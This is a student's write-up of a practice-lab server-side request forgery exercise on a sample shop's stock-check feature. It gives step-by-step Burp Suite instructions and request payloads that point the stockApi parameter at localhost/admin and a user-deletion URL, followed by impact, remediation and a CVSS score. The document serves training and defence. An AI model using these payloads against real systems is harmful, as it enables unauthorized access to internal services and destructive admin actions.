# Basic SSRF Against the Local Server

**Name:** Siddharth R  
**Roll:** 23BCS10076  

![alt text](image.png)

![alt text
](image-1.png)

## Description

The application is vulnerable to Server-Side Request Forgery (SSRF) in the stock check functionality. The application accepts a user-supplied URL and uses it to retrieve stock information from an internal service.

Because the server does not properly validate or restrict the destination of outbound requests, an attacker can manipulate the target URL and force the server to access internal resources that are not directly accessible from the internet.

In this lab, the vulnerability is exploited to access the internal administrative interface hosted on localhost and perform an administrative action to delete the user `carlos`.

---

## Steps to Exploit

1. Attempt to access the administrative interface directly:

```text
/admin
```

2. Observe that access is denied.
3. Navigate to any product page.
4. Click **Check Stock**.
5. Intercept the request using Burp Suite.
6. Locate the request containing the `stockApi` parameter.

Example:

```http
POST /product/stock HTTP/1.1

stockApi=http://stock.weliketoshop.net:8080/product/stock/check
```

7. Send the request to Burp Repeater.
8. Modify the `stockApi` parameter to target the internal administration panel:

```text
http://localhost/admin
```

9. Send the request.
10. Observe that the response contains the administrative interface.
11. Review the HTML source and identify the administrative action used to delete users.
12. Modify the `stockApi` parameter to:

```text
http://localhost/admin/delete?username=carlos
```

13. Send the request.
14. The internal request is performed by the server.
15. The user account is deleted and the lab is solved.

---

## Proof of Concept

### Original Request

```http
POST /product/stock HTTP/1.1

stockApi=http://stock.weliketoshop.net:8080/product/stock/check
```

### SSRF Payload

```http
POST /product/stock HTTP/1.1

stockApi=http://localhost/admin
```

### Administrative Action

```http
POST /product/stock HTTP/1.1

stockApi=http://localhost/admin/delete?username=carlos
```

### Result

```text
Administrative interface accessed.
User carlos deleted successfully.
```

The server performs requests to internal resources on behalf of the attacker.

---

## Impact

- Access to internal systems and services.
- Bypass of network access controls.
- Exposure of administrative functionality.
- Unauthorized execution of privileged actions.
- Potential access to internal APIs and sensitive data.
- Increased risk of full server compromise when chained with other vulnerabilities.

---

## Mitigation / Remediation

1. Restrict outbound requests to approved destinations.
2. Implement allow-list validation for URLs.
3. Block requests to localhost and internal IP ranges.
4. Disable unnecessary server-side URL fetching functionality.
5. Apply network segmentation and firewall controls.
6. Validate URL schemes and hostnames before processing requests.
7. Conduct regular SSRF security assessments.

---

## CVSS Score

**CVSS v3.1 Score: 8.8 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Simple URL manipulation)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application environment)

**Confidentiality Impact:** High (Access to internal resources and sensitive data)

**Integrity Impact:** High (Ability to perform administrative actions)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application is vulnerable to Server-Side Request Forgery because user-controlled URLs are fetched without sufficient validation. An attacker can abuse this functionality to access internal services that are otherwise inaccessible and perform privileged actions. Proper URL validation, outbound request restrictions, and network segmentation are required to mitigate SSRF vulnerabilities.
